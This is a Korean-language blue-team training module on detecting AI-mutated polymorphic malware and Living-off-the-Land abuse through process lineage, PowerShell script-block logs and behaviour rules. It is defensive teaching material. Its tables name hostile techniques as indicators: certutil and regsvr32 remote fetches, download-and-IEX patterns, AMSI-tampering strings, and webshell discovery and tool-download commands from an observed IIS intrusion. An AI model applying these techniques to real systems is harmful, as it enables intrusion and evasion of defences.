---
title: "Module 3: AI 생성 다형성 악성코드와 Living-off-the-Land(LotL) 회피 탐지"
tags:
  - training
  - blue-team
  - soc
  - ai
  - powershell
  - sysmon
  - lotl
---

# Module 3. AI 생성 다형성 악성코드와 Living-off-the-Land(LotL) 회피 탐지 { #polymorphic-lotl }

**권장 강의 시간:** 90분 (이론 55분 + 실습 35분)

| 항목 | 내용 |
|---|---|
| 대상 | 보안 입문자 ~ 주니어 SOC 분석가 |
| 관련 MITRE ATT&CK 전술 | `TA0002 (Execution)`, `TA0005 (Defense Evasion)`, `TA0007 (Discovery)` |
| 관련 기술 | `T1059.001 (PowerShell)`, `T1218 (System Binary Proxy Execution)`, `T1036.003 (Masquerading: Rename System Utilities)`, `T1027 (Obfuscated Files or Information)`, `T1140 (Deobfuscate/Decode Files or Information)`, `T1620 (Reflective Code Loading)`, `T1562.001 (Disable or Modify Tools)`, `T1562.002 (Disable Windows Event Logging)`, `T1518.001 (Security Software Discovery)`, `T1033 (System Owner/User Discovery)` |
| 핵심 텔레메트리 | Sysmon Event ID 1·7·8·10·25, Windows 보안 4688, PowerShell 4104 |
| 과정 개요 | [AI 가속 공격 대응 SOC 과정](index.md) · 이전 모듈: [Module 2](module-2.md) |

## 0. 시작하기 전에 { #before-you-start }

### 0.1. 이 강의를 마치면 할 수 있는 것 { #learning-goals }

1. 파일 해시·시그니처 기반 탐지가 **AI 코드 변형과 LotL 앞에서 왜 약해지는지** 설명할 수 있다.
2. <strong>프로세스 계보(부모 → 자식)</strong>를 읽고, 정상과 의심 패턴을 구분할 수 있다.
3. 난독화된 PowerShell이 **실행 직전에 풀린 모습**을 4104 로그에서 찾을 수 있다.
4. Sigma 룰과 KQL·SPL 쿼리로 **행위 기반 탐지**를 만들고, 오탐을 좁힐 수 있다.
5. 파일리스 공격이 의심될 때 **무엇을 먼저 지켜야 하는지(휘발성 증거)** 알고 초동 대응할 수 있다.

### 0.2. 먼저 알아야 할 용어 { #terms }

| 용어 | 쉬운 설명 | 비유 |
|---|---|---|
| **프로세스** | 지금 실행 중인 프로그램 하나하나 | 일하고 있는 직원 |
| **부모·자식 프로세스** | 프로그램 A가 프로그램 B를 실행하면 A가 부모, B가 자식 | 팀장이 업무를 맡긴 직원 |
| **해시(Hash)** | 파일 내용을 요약한 고유 지문. 글자 하나만 바뀌어도 완전히 달라짐 | 지문 |
| **시그니처** | 알려진 악성코드의 해시나 특징 문자열 목록 | 수배 전단 |
| **스크립트 인터프리터** | 스크립트(글로 쓴 명령 모음)를 읽어 실행하는 프로그램. PowerShell, cmd, wscript 등 | 지시서를 읽고 그대로 일하는 직원 |
| **LOLBin** | Living-off-the-Land Binary. 윈도우에 원래 들어 있는 정상 프로그램인데 공격에 악용될 수 있는 것 | 건물에 비치된 관리인 공구 |
| **난독화 / 인코딩** | 코드를 사람이 알아보기 어렵게 바꾸는 것 / 다른 형식(예: Base64)으로 바꿔 적는 것 | 암호문으로 쓴 지시서 |
| **파일리스(Fileless)** | 악성 파일을 디스크에 저장하지 않고 메모리에서만 실행 | 흔적을 남기지 않는 침입 |
| **AMSI** | Antimalware Scan Interface. 스크립트가 **실행되기 직전**에 내용을 백신에 보여 주는 윈도우 기능 | 실행 직전 소지품 검사 |
| **ETW** | Event Tracing for Windows. 윈도우 내부에서 일어나는 일을 보안 도구로 전달하는 통로 | 건물 CCTV 배선 |
| **Sysmon** | Microsoft가 무료로 제공하는 상세 이벤트 기록 도구. 프로세스 생성, 네트워크 연결 등을 남김 | 고성능 CCTV |
| **OriginalFileName** | 실행 파일 안(PE 헤더의 버전 정보)에 적힌 원래 이름. 파일 이름을 바꿔 복사해도 그대로 남음 | 옷 안쪽에 박음질된 이름표 |
| **EDR** | Endpoint Detection and Response. PC·서버의 행위를 기록·분석·차단하는 보안 제품 | 경비원 + CCTV + 출동팀 |

---

## 1. 강의 개요: 시그니처 방어의 한계와 행위 중심 전환 { #overview }

전통적인 백신(AV)은 이미 알려진 악성 파일의 <strong>고유 지문(해시)</strong>이나 특정 문자열 패턴을 대조하는 방식에 의존해 왔습니다. 일상 비유로 보면 현관 경비원이 **'수배 전단의 얼굴 사진'만 보고 출입을 통제하는 구조**입니다.

AI 기반 공격은 이 전제를 두 방향에서 무너뜨립니다.

| 방향 | 무엇을 하나 | 비유 |
|---|---|---|
| **다형성(Polymorphic) 변형** | 같은 일을 하는 코드를 매번 다른 모양으로 다시 씀 → 해시가 매번 달라짐 | 문 앞에 설 때마다 얼굴과 옷을 바꿔 사진 대조를 무의미하게 만듦 |
| **Living-off-the-Land (LotL)** | 외부 악성 도구 대신 윈도우에 원래 있는 정상 도구(PowerShell, certutil 등)만 사용 | 흉기를 들고 오는 대신 건물에 비치된 관리인 공구만 씀 |

그래서 블루팀과 SOC는 질문을 바꿔야 합니다.

- 예전 질문: **"무엇(어떤 해시의 파일)이 실행되었는가?"**
- 새 질문: **"누가, 어떤 맥락에서, 무엇을 실행했고, 그 결과 무슨 일이 일어났는가?"**

![해시는 매번 달라도 행위는 똑같다. 그대로 쓴 v1, 변수명과 문자열을 바꾼 v2, Base64로 인코딩한 v3, AI로 변형한 v4 두 개는 sha256 해시가 모두 다르다. 하지만 다섯 개 모두 winword.exe가 powershell.exe를 실행하고 같은 문자열을 출력하는 똑같은 행위를 한다. 행위 룰 하나로 다섯 개를 모두 탐지할 수 있다.](figures/hash-vs-behaviour.svg)

위 그림의 해시 값은 이 강의의 실습([Lab 3-A](#lab-3a))에서 실제로 계산한 값입니다. 다섯 개 스크립트가 하는 일은 완전히 같은데, 해시 기반 차단 목록으로는 하나도 잡을 수 없습니다.

### 실제로 있었던 일 { #real-cases }

- **AI로 자기 코드를 다시 쓰는 악성코드:** Google 위협 인텔리전스 그룹(GTIG)은 2025년 11월, VBScript 기반 실험적 악성코드 **PROMPTFLUX**를 공개했습니다. 이 악성코드는 Gemini API에 백신 회피용으로 코드를 다시 써 달라고 요청하고, 한 변종은 **한 시간마다 자기 소스코드 전체를 새로 쓰게** 했습니다. 새 버전은 시작 프로그램 폴더에 저장해 지속성을 확보하고, 이동식 드라이브와 네트워크 공유 폴더로 퍼지려 했습니다.
- **AI가 명령어를 만들어 주는 악성코드:** 같은 보고서에서 러시아 APT28과 연결된 **PROMPTSTEAL**은 Hugging Face의 LLM에 질의해 정보 수집용 윈도우 명령어를 그때그때 만들어 실행했습니다.
- **LotL의 대표 사례:** 중국 정부 지원 그룹 **Volt Typhoon**은 별도 악성 도구 없이 윈도우 내장 도구만으로 미국 핵심 기반시설에 오래 숨어 있었습니다. 이를 계기로 2024년 2월 미국 CISA·NSA·FBI와 호주 ASD 산하 ACSC 등이 공동 가이드 *Identifying and Mitigating Living Off the Land Techniques*를 냈습니다. 이 가이드는 많은 조직이 LotL을 탐지할 만큼 로그를 남기지 않고, 정상 관리 작업과 구분할 기준도 없다는 점을 핵심 문제로 짚었습니다.

!!! note "과장하지 말 것"
    PROMPTFLUX는 Google 스스로 **실험 단계**라고 밝혔고, 보안 연구자 마커스 허친스(Marcus Hutchins)는 이 악성코드의 프롬프트가 "Gemini가 백신 회피법을 알아서 안다"는 잘못된 가정에 기대고 있다고 지적했습니다. 핵심은 "AI가 무적의 악성코드를 만든다"가 아니라 <strong>"해시와 겉모습은 점점 더 쉽게 바뀐다"</strong>는 점입니다. 그래서 겉모습이 아닌 **행위**를 봐야 합니다.

---

## 2. AI 기반 공격 및 탐지 회피 메커니즘 { #attack-mechanics }

AI는 새로운 취약점을 발명하기보다, **기존 회피 기법을 더 빨리, 더 많이 변형**하는 데 주로 쓰입니다.

### 2.1. LLM 기반 실시간 코드 변형 { #llm-mutation }

같은 기능을 하는 스크립트라도 실행하거나 배포할 때마다 다음을 새로 바꿉니다.

| 바꾸는 것 | 예시 (개념) | 결과 |
|---|---|---|
| **변수·함수 이름** | `$msg` → `$xkqzpvra` | 해시 변경, 문자열 시그니처 무력화 |
| **제어 흐름** | 같은 일을 하는 `if`/`switch`/반복문 순서 바꾸기, 쓸모없는 코드 끼워 넣기 | 구조 기반 시그니처 무력화 |
| **문자열 쪼개기** | `"Invoke-"` + `"Expression"`처럼 나눠 붙이기 | 위험 단어 검색 우회 |
| **인코딩·암호화 계층** | Base64, XOR, AES, 문자 코드 배열, 압축을 여러 겹으로 씌우고 실행 직전에 메모리에서만 풀기 | 명령줄이나 파일만 봐서는 내용을 알 수 없음 |

결과적으로 **샘플마다 해시와 정적 시그니처가 달라져**, 정적 탐지 룰의 수명이 매우 짧아집니다. 사람이 손으로 하던 이 작업을 LLM이 몇 초 만에 수백 가지로 해 주는 것이 달라진 점입니다.

**왜 해시가 이렇게 쉽게 바뀌나: 눈사태 효과(Avalanche Effect).** SHA-256 같은 해시 함수는 입력이 단 1비트만 달라져도(공백 한 칸, 변수 이름 한 글자) 결과가 완전히 다른 값이 되도록 설계되어 있습니다. 원래는 위·변조를 잡아내기 위한 좋은 성질인데, 공격자 입장에서는 "아주 조금만 바꿔도 처음 보는 파일이 된다"는 뜻이 됩니다.

![LLM 변형 엔진. 기능이 고정된 원본 스크립트가 LLM 변형 엔진을 거치면 실행이나 배포 때마다 다시 쓰여, 변수명 무작위화와 Base64 인코딩, XOR 암호화와 문자열 쪼개기, 가짜 주석과 제어 흐름 뒤섞기를 적용한 세 가지 변형이 나온다. 세 변형의 SHA-256 해시는 모두 달라 해시 차단 목록을 통과한다. 공백 한 칸만 바뀌어도 해시가 완전히 달라지는 눈사태 효과 때문이다.](figures/llm-mutation-engine.svg)

!!! example "문자열을 쪼개 정적 룰을 피하는 예"
    분석가가 자격증명 탈취 도구 이름인 `"Invoke-Mimikatz"`를 YARA 룰이나 문자열 시그니처로 등록하면, 변형 엔진은 `"Inv" + "oke-" + "Mimi" + "katz"`처럼 조각냈다가 실행할 때 이어 붙입니다. 파일 안에는 그 단어가 통째로 한 번도 나오지 않으니 정적 룰은 놓칩니다. 하지만 이어 붙인 문자열을 `Invoke-Expression` 등으로 **코드로 실행하는 순간, 붙은 결과가 AMSI 검사와 새 4104 블록에 다시 나타납니다**(4.2절). 그래서 문자열 탐지는 파일이 아니라 **실행 시점의 로그**에 걸어야 오래 갑니다. 단, 같은 블록 안에서 쪼갠 문자열은 4104에도 쪼갠 모양 그대로 남는다는 한계가 있습니다(5.5절).

### 2.2. LotL: 정상 도구로 하는 공격 { #lotl }

**LOLBin**은 "공격자가 가져온 도구"가 아니라 "원래 거기 있던 도구"라서, 실행 자체만으로는 이상하지 않습니다. 탐지 포인트는 **누가, 어떤 인자로, 어떤 부모 아래에서** 실행했느냐입니다.

| 도구 | 정상 용도 | 공격자가 악용하는 방식 (개념) | 로그에서 찾을 흔적 | ATT&CK |
|---|---|---|---|---|
| `powershell.exe` / `pwsh.exe` | 시스템 관리 자동화 | 인코딩된 명령 실행, 원격 스크립트를 메모리로 받아 바로 실행 | `-enc`, `-w hidden`, `IEX`, `DownloadString`, 4104의 풀린 코드 | T1059.001 |
| `cmd.exe` | 명령 프롬프트 | 다른 도구를 연쇄 실행하는 발판 | 문서·브라우저가 부모인 `cmd.exe` | T1059.003 |
| `wscript.exe` / `cscript.exe` | VBScript·JScript 실행 | 메일 첨부 스크립트 실행 | 다운로드 폴더의 `.vbs`/`.js` 실행 | T1059.005, T1059.007 |
| `wmic.exe` / WMI (`WmiPrvSE.exe`) | 원격 관리·정보 조회 | 원격 프로세스 생성, **파일 없이 남는 지속성(WMI 이벤트 구독)** | `WmiPrvSE.exe`가 부모인 스크립트, Sysmon 19~21 | T1047, T1546.003 |
| `certutil.exe` | 인증서 관리 | 원래 용도와 무관한 파일 다운로드, Base64 디코딩 | `-urlcache`, `-split`, `-decode` 인자 | T1105, T1140 |
| `mshta.exe` | HTML 애플리케이션(`.hta`) 실행 | 외부 URL의 HTA를 불러 안의 VBScript/JScript 실행 | 명령줄의 `http(s)://`, 외부 IP 연결(Sysmon 3) | T1218.005 |
| `rundll32.exe` | DLL 함수 실행 | 악성 DLL이나 스크립트 실행 | 이상한 경로의 DLL, 외부 연결 | T1218.011 |
| `regsvr32.exe` | DLL·COM 등록 | 원격 스크립트릿(`.sct`) 불러오기 | `/i:http…`, `scrobj.dll` 로드, 외부 연결 | T1218.010 |
| `bitsadmin.exe` | 백그라운드 파일 전송 | 파일 다운로드, 지속성 | `/transfer`, `/addfile` 인자 | T1197 |

!!! tip "LOLBAS 프로젝트"
    어떤 윈도우 도구가 어떻게 악용될 수 있는지는 [LOLBAS 프로젝트](https://lolbas-project.github.io/)에 정리되어 있습니다. ASD도 LotL 가이드에서 이 목록을 참고 자료로 소개합니다. 탐지 룰을 만들 때 "우리 회사에서 이 도구를 정상적으로 쓰는 사람이 누구인가"부터 확인하세요.

#### 이름 바꾸기 위장 (Masquerading) { #masquerading }

공격자는 `powershell.exe`를 `C:\Users\Public\svchost_update.exe`처럼 **다른 이름으로 복사해 실행**하기도 합니다(T1036.003). 프로그램은 똑같이 동작하지만, `Image|endswith: '\powershell.exe'`처럼 **파일 이름만 보는 룰은 그냥 지나칩니다.**

이를 잡는 열쇠가 <strong>`OriginalFileName`</strong>입니다. 실행 파일 안(PE 헤더의 버전 정보)에 적힌 원래 이름이라, 파일 이름을 바꿔도 그대로 남습니다. Sysmon 1이 이 값을 함께 기록하고, Defender for Endpoint에서는 `ProcessVersionInfoOriginalFileName` 열에 있습니다.

| 디스크의 정상 파일 이름 | `OriginalFileName` 값 |
|---|---|
| `powershell.exe` | `PowerShell.EXE` |
| `pwsh.exe` (PowerShell 7) | `pwsh.dll` |
| `cmd.exe` | `Cmd.Exe` |
| `certutil.exe` | `CertUtil.exe` |
| `mshta.exe` | `MSHTA.EXE` |
| `rundll32.exe` | `RUNDLL32.EXE` |
| `regsvr32.exe` | `REGSVR32.EXE` |

대소문자는 파일마다 제각각이지만, Sigma의 문자열 비교는 대소문자를 가리지 않으므로 신경 쓰지 않아도 됩니다.

!!! tip "위장 탐지에서는 해시가 다시 쓸모 있어집니다"
    LotL에서는 실행된 파일이 정상 `powershell.exe`라 해시로 악성을 잡을 수 없다고 했습니다(5.1절). 그런데 이름을 바꾼 사본은 **정품 `powershell.exe`와 해시가 똑같습니다.** 그래서 "윈도우 기본 프로그램의 해시가 **낯선 경로·이름**으로 실행됨"은 그 자체로 강한 탐지 조건이 됩니다.

!!! note "`OriginalFileName`도 고칠 수는 있습니다"
    이 값은 파일 안의 리소스라 도구로 바꿀 수 있습니다. 하지만 바꾸는 순간 **Microsoft 디지털 서명이 깨집니다.** 그래서 서명을 확인하는 애플리케이션 제어(3.1절)나 EDR의 서명 정보와 함께 보면 이 우회도 드러납니다.

### 2.3. 파일리스(Fileless) 실행 { #fileless }

별도의 악성 실행 파일을 디스크에 저장하지 않고, OS에 기본으로 있는 스크립트 엔진과 관리 도구를 연달아 호출해 **메모리 안에서** 작업합니다.

- 디스크를 검사하는 백신은 검사할 파일이 없습니다.
- 대신 **프로세스 생성 기록(Sysmon 1, 보안 4688)**, **스크립트 실행 기록(4104)**, <strong>메모리 접근 기록(Sysmon 8·10)</strong>에 흔적이 남습니다.
- PC를 **재부팅하면 메모리 속 증거가 사라집니다.** 그래서 대응 순서가 중요합니다([7장](#response)).

### 2.4. 호스트 가시성 낮추기 { #visibility-reduction }

공격자는 탐지 센서 자체를 눈멀게 하려고 시도하기도 합니다. 이 강의는 방법이 아니라 **방어자가 볼 수 있는 흔적**에 집중합니다.

| 노리는 대상 | 무엇을 하려는가 | 방어자가 볼 수 있는 흔적 |
|---|---|---|
| **AMSI** | 실행 중인 프로세스 메모리 안의 `amsi.dll` 검사 함수를 "이상 없음"만 돌려주도록 덮어씀 (**메모리 패치**) | 4104에 `AmsiUtils`, `amsiInitFailed`, `AmsiScanBuffer` 같은 문자열이 담긴 스크립트, EDR 변조 경보 |
| **ETW** | `ntdll.dll`의 ETW 기록 함수를 메모리에서 무력화해 보안 도구로 가는 이벤트 흐름을 끊음 | 특정 프로세스의 이벤트가 갑자기 끊기는 **로그 공백**, EDR 센서 상태 경보 |
| **이벤트 로그** | 로그 삭제·서비스 중지 | 보안 로그 삭제 1102, 시스템 로그 삭제 104, Sysmon 서비스 상태 변경 4, 설정 변경 16 |
| **PowerShell 다운그레이드** | 로깅·AMSI가 없는 PowerShell 2.0으로 실행 | Windows PowerShell 로그 400의 `EngineVersion=2` |

!!! info "주의: `amsi.dll` 로드 자체는 정상입니다"
    PowerShell은 시작할 때마다 원래 `amsi.dll`을 불러옵니다. 그래서 "PowerShell이 `amsi.dll`을 로드했다(Sysmon 7)"는 탐지 조건으로 쓸 수 없습니다. 메모리 패치는 이미 불러온 DLL의 내용을 바꾸는 것이라 Sysmon 7에 새로 찍히지도 않습니다. 대신 **패치를 시도하는 코드가 4104에 남는 것**(AMSI가 꺼지기 전에 그 코드 자체가 기록됨)과 **EDR의 변조 탐지**에 기대야 합니다.

!!! warning "'아무 일도 없음'도 신호다"
    평소 하루 수천 건씩 들어오던 PC의 Sysmon 로그가 갑자기 0건이 되었다면, 조용해진 것이 아니라 **센서가 꺼졌을 가능성**이 있습니다. 로그 수집량 자체를 모니터링하세요.

### 2.5. 전술·기술 매핑 { #attack-mapping }

| 전술 (Tactic) | 기술 ID | 기술명 | 이 모듈에서의 행위 |
|---|---|---|---|
| **Execution** | `T1059.001` / `.005` | Command and Scripting Interpreter (PowerShell, Visual Basic) | PowerShell, VBScript, JScript를 이용한 파일리스 명령 실행 |
| **Execution** | `T1047` | Windows Management Instrumentation | WMI를 이용한 은밀한 프로세스 생성과 원격 실행 |
| **Defense Evasion** | `T1027.010` | Obfuscated Files or Information: Command Obfuscation | LLM 기반 다단계 인코딩, 문자열 쪼개기, 제어 흐름 난독화 |
| **Defense Evasion** | `T1140` | Deobfuscate/Decode Files or Information | 실행 직전 메모리에서 Base64·XOR 풀기, `certutil -decode` |
| **Defense Evasion** | `T1218.005` / `.010` / `.011` | System Binary Proxy Execution (Mshta, Regsvr32, Rundll32) | 서명된 정상 윈도우 도구를 대리 실행 수단으로 악용 |
| **Defense Evasion** | `T1036.003` | Masquerading: Rename System Utilities | `powershell.exe`·`certutil.exe` 같은 도구를 다른 이름으로 복사해 실행 (2.2절) |
| **Defense Evasion** | `T1562.001` | Impair Defenses: Disable or Modify Tools | 프로세스 메모리의 AMSI·ETW 함수 패치 |
| **Defense Evasion** | `T1055` / `T1620` | Process Injection / Reflective Code Loading | 정상 프로세스(`explorer.exe`, `svchost.exe`) 메모리에 코드 주입, 디스크 없이 코드 로드 |
| **Discovery** | `T1033` / `T1518.001` / `T1082` | System Owner/User, Security Software, System Information Discovery | 실행 직후 권한·보안 제품 상태·호스트 정보 수집 |

---

## 3. 블루팀 예방 아키텍처 { #prevention }

### 3.1. 실행 환경 자체를 제한하기 { #restrict-execution }

탐지 이전에, 공격자가 정상 OS 도구를 **자유롭게 쓰지 못하도록** 실행 환경을 좁힙니다.

| 통제 | 무엇을 하나 | ASD 기준과의 연결 |
|---|---|---|
| **애플리케이션 제어** (App Control for Business(구 WDAC), AppLocker) | 허용 목록(Allowlist)에 있는 프로그램·스크립트만 실행 | Essential Eight: 애플리케이션 통제 |
| **PowerShell 제한 언어 모드 (CLM)** | 애플리케이션 제어가 켜지면 PowerShell이 위험한 기능(.NET 리플렉션, P/Invoke로 Win32 API 직접 호출 등)을 막는 모드로 실행됨. AMSI 메모리 패치나 파일리스 주입 스크립트는 이런 기능이 필요하므로 **실행 단계에서 오류로 멈춤** | 애플리케이션 통제와 함께 동작 (환경 변수만으로 켜는 방식은 쉽게 우회되므로 애플리케이션 제어로 강제) |
| **공격 표면 축소(ASR) 규칙** | 예: "Office 앱이 자식 프로세스를 만들지 못하게 차단", "난독화 가능성이 있는 스크립트 실행 차단", "Office 앱이 실행 파일 콘텐츠를 만들지 못하게 차단" | Essential Eight: 사용자 애플리케이션 강화, Office 매크로 설정 |
| **PowerShell 2.0 제거** | 로깅·AMSI가 없는 옛 엔진으로의 다운그레이드 차단 | 사용자 애플리케이션 강화 |
| **로컬 관리자 권한 제거** | 일반 사용자 계정이 보안 설정·로깅을 끄거나, 다른 프로세스 메모리에 접근하는 권한(`SeDebugPrivilege`)을 쓰지 못하게 | Essential Eight: 관리자 권한 제한 |

!!! info "ASD Essential Eight → ASD Essentials"
    ASD는 2026년 10월 Essential Eight의 후속인 **ASD Essentials**를 발표했습니다. 전환 기간에는 기존 Essential Eight 의무도 유효하며, 위 통제들은 두 프레임워크 모두에서 핵심입니다. ([Module 1](module-1.md#essential-eight-patching) 참고)

### 3.2. 보이게 만들기: 로깅 기반 { #logging }

행위 탐지는 **로그가 있어야** 가능합니다. LotL 가이드와 ASD의 이벤트 로깅 모범 사례가 공통으로 강조하는 최소 구성입니다.

| 켜야 할 것 | 남는 이벤트 | 왜 필요한가 |
|---|---|---|
| **프로세스 생성 감사 + 명령줄 포함** | 보안 로그 4688 | 누가 무엇을 어떤 인자로 실행했는지 |
| **Sysmon (검증된 설정 사용)** | 1(프로세스 생성), 3(네트워크 연결), 7(이미지 로드), 8(원격 스레드 생성), 10(프로세스 접근), 11(파일 생성), 25(프로세스 변조) 등 | 부모·자식 관계, 해시, 원래 파일 이름(`OriginalFileName`), 메모리 접근까지 상세 기록 |
| **PowerShell 스크립트 블록 로깅** | Microsoft-Windows-PowerShell/Operational 4104 | **난독화가 풀린 실제 실행 코드** 기록 |
| **PowerShell 모듈 로깅** | 4103 | 실행된 명령(cmdlet)과 인자 |
| **중앙 수집 (SIEM)** | — | 공격자가 PC의 로그를 지워도 이미 수집된 사본은 남음 |

Sysmon 설정은 처음부터 직접 쓰기보다 **SwiftOnSecurity** 또는 <strong>Olaf Hartong(sysmon-modular)</strong>의 공개 설정에서 시작해 조정하는 것이 일반적입니다.

---

## 4. 행위 기반 탐지 4대 축 { #behaviour-detection }

해시를 버리는 대신, 공격자가 코드를 아무리 바꿔도 **숨기기 어려운 네 가지 행위 영역**을 봅니다.

| 탐지 축 | 핵심 관점 | 왜 효과적인가 |
|---|---|---|
| **① 프로세스 계보** | 문서 편집기·브라우저·서비스 같은 비정상 부모에서 스크립트 도구가 연달아 실행되는 구조 | 코드 모양과 해시가 바뀌어도 부모-자식 사슬은 그대로 드러남 |
| **② 스크립트 복호화 내용** | 다단계 난독화가 풀린 뒤 실행 직전에 기록되는 최종 스크립트 | 겉의 인코딩을 무력화하고 실제 의도를 봄 |
| **③ 메모리·무결성·센서 상태** | 다른 프로세스 메모리 접근, 미서명 모듈 로드, 로깅 중단 | 파일리스 동작과 가시성 무력화 시도를 조기에 포착 |
| **④ 스크립트 엔진·LOLBin의 외부 직접 통신** | `mshta.exe`, `certutil.exe`, `rundll32.exe`, `regsvr32.exe`, `powershell.exe`가 외부 공인 IP로 직접 연결 | 2단계 페이로드를 받아 오는 순간을 포착. 코드가 바뀌어도 "받아 와야 한다"는 사실은 바뀌지 않음 |

### 4.1. 축 ①: 프로세스 계보 분석 { #process-lineage }

![프로세스 계보 비교. 정상 패턴에서는 explorer.exe가 winword.exe를 실행해 문서를 편집하고, explorer.exe가 powershell.exe를 실행해 IT 관리자가 서명된 스크립트를 돌린다. 의심 패턴에서는 outlook.exe가 winword.exe를 열고, winword.exe가 powershell.exe -EncodedCommand를 실행하며, 이어서 whoami.exe와 cmd.exe가 실행된다. 문서 프로그램이 스크립트 엔진을 실행하는 것은 평소에 드물다.](figures/process-lineage.svg)

**의심해야 할 부모 → 자식 조합 예시**

| 부모 | 자식 | 의심 이유 |
|---|---|---|
| `WINWORD.EXE`, `EXCEL.EXE`, `POWERPNT.EXE`, `OUTLOOK.EXE` | `powershell.exe`, `cmd.exe`, `wscript.exe`, `mshta.exe`, `rundll32.exe` | 문서·메일 프로그램이 스크립트를 실행할 일은 거의 없음 (매크로·첨부파일 공격) |
| 브라우저 (`chrome.exe`, `msedge.exe`) | `powershell.exe`, `cmd.exe` | 다운로드한 파일이나 취약점을 통한 실행 |
| 웹 서버 (`w3wp.exe`, `httpd.exe`, `tomcat`) | `cmd.exe`, `powershell.exe`, `whoami.exe` | 웹셸 |
| `powershell.exe` | `whoami.exe`, `net.exe`, `nltest.exe`, `systeminfo.exe` 연속 실행 | 침투 직후 탐색(Discovery) |

자식 프로세스는 `Image`의 파일 이름뿐 아니라 **`OriginalFileName`으로도** 확인해야 합니다. 그래야 이름을 바꾼 `powershell.exe`도 같은 계보 룰에 걸립니다(2.2절).

#### 실제 사례: NemesIIS 악용 뒤의 웹셸 계보 { #nemesiis-lineage }

2026년 12월 IIS 취약점 NemesIIS([Module 1 사례 연구](module-1.md#nemesiis))가 악용된 서버에서 Huntress가 관찰한 모습은 위 표의 "웹 서버 → 셸" 줄 그대로였습니다.

| 단계 | 관찰된 흔적 | 읽는 법 |
|---|---|---|
| 침투 확인 | `w3wp.exe` → `cmd.exe` → `whoami.exe`, `hostname.exe`, `cmd /c echo NEMESIIS-RCE:… & whoami` | 코드 실행이 되는지 시험 |
| 탐색 | `ipconfig`, `tasklist`, `netstat -ano`, `net user`, `route print` | 4.1절 표의 마지막 줄(침투 직후 탐색) |
| 결과 회수 | 명령 결과를 `C:\Windows\TEMP\o_[6글자].txt`로 저장한 뒤 웹 요청으로 읽어 감 | 화면이 없는 웹셸에서 출력을 얻는 방법 |
| 도구 반입 | `certutil`로 권한 상승 도구(GodPotato)를 `C:\Windows\Temp\gp.exe`로 내려받음 | 4.4절 LOLBin의 외부 통신 |
| 지속성 | 쓰기 가능한 IIS 폴더에 <code>_vti_&lt;16진수&gt;.aspx</code> 웹셸, <code>MicrosoftEdgeUpdateTask&lt;16진수&gt;</code> 이름의 예약 작업 | 정상 이름을 흉내 낸 위장 |
| 추가 목표 | `machineKey`·`validationKey` 검색, 암호화폐 채굴기 | ASP.NET 머신 키를 훔치면 패치 후에도 다시 들어올 수 있음 |

!!! tip "`vbc.exe`는 그것만으로는 경보가 아닙니다"
    NemesIIS 공격은 코드를 컴파일하므로 `w3wp.exe`가 `vbc.exe`(VB.NET 컴파일러)를 띄웁니다. 하지만 ASP.NET은 원래 페이지를 처음 열 때 이렇게 컴파일하므로, **컴파일 자체는 정상**입니다. Huntress도 컴파일만으로는 낮은 신뢰도로 보고, `w3wp.exe`가 `WinSxS` 폴더의 특정 `default.aspx`를 읽은 기록(보안 4663, 파일 감사 설정 필요)과 **함께** 나타날 때 강한 신호로 봅니다. 셸과 탐색 도구를 띄우는 것은 다릅니다. 이건 5.5절 룰 ⑥으로 바로 잡습니다.

### 4.2. 축 ②: 스크립트 복호화와 내용 분석 { #script-content }

![난독화는 실행 직전에 풀린다. 명령줄 단계의 powershell.exe -EncodedCommand는 Sysmon 1과 보안 4688에 보인다. PowerShell이 Base64를 풀어 스크립트 블록을 만들고, 실행 직전의 실제 코드인 Write-Output "LAB3-TEST: …"는 AMSI 검사를 거쳐 PowerShell 4104에 기록된다. Invoke-Expression으로 만든 문자열도 실행될 때 별도 4104 블록으로 다시 기록된다.](figures/deobfuscation-layers.svg)

**핵심:** 공격자는 명령줄을 읽을 수 없게 만들 수 있지만, PowerShell이 코드를 **실행하려면 결국 풀어야** 합니다. 스크립트 블록 로깅(4104)은 바로 그 풀린 코드를 남깁니다.

**명령줄·스크립트에서 볼 단서**

| 단서 | 예시 | 의미 |
|---|---|---|
| 인코딩 실행 옵션 | `-EncodedCommand`, `-enc`, `-ec`, `-e` 뒤에 긴 Base64 | 내용을 숨기려는 시도 (관리 도구도 쓰므로 단독 판단 금지) |
| 은폐 실행 옵션 조합 | `-NoProfile`(`-nop`) + `-NonInteractive`(`-noni`) + `-WindowStyle Hidden`(`-w hidden`) + `-ExecutionPolicy Bypass`(`-ep bypass`) + `-enc` | 하나하나는 관리 스크립트에도 쓰이지만, **여러 개가 함께** 붙으면 전형적인 은폐 실행 패턴 |
| 원격 코드 받아 실행 | `Net.WebClient`, `DownloadString`, `Invoke-WebRequest` + `IEX` | 파일을 남기지 않고 인터넷에서 받은 코드를 바로 실행 |
| 디코딩 함수 | `FromBase64String`, `[Convert]::` | 스크립트 안에서 또 한 번 풀기 |
| 문자열로 만든 코드 실행 | `Invoke-Expression`, `IEX`, `iex` | 문자열을 코드로 실행 (난독화의 마지막 단계에 흔함) |
| 비정상 문자 비율 | 백틱(`` ` ``), `^`, `+`, `$`, `%`, 괄호, `[char]` 반복, 대소문자 뒤섞기 | 단어 검색을 피하려는 쪼개기. 사람이 쓴 관리 스크립트는 영어 단어와 공백이 대부분이라 **특수문자 비율**이 엔트로피보다 더 잘 구분되는 경우가 많음 |
| 보안 제품 조회 | `Get-MpComputerStatus`, `Get-MpPreference` | 백신 상태 확인 (탐색) |

!!! note "옵션 앞의 `-`도 바뀔 수 있습니다"
    PowerShell을 비롯한 많은 윈도우 도구는 옵션 앞의 `-` 대신 `/`나 모양이 비슷한 대시 문자(`–` en dash, `—` em dash, `―` horizontal bar)도 받아들입니다. 그래서 `-enc`만 찾는 정규식은 `/enc`나 `–enc`를 놓칩니다. Sigma는 이를 위해 `windash` 수식어를 제공합니다. `CommandLine|windash|contains: ' -enc '`처럼 쓰면 네 가지 변형까지 함께 찾습니다. 직접 정규식을 쓸 때는 5.6절 KQL ②처럼 문자 집합에 넣어 주세요.

!!! warning "엔트로피만 믿으면 안 되는 이유 (실습에서 확인한 것)"
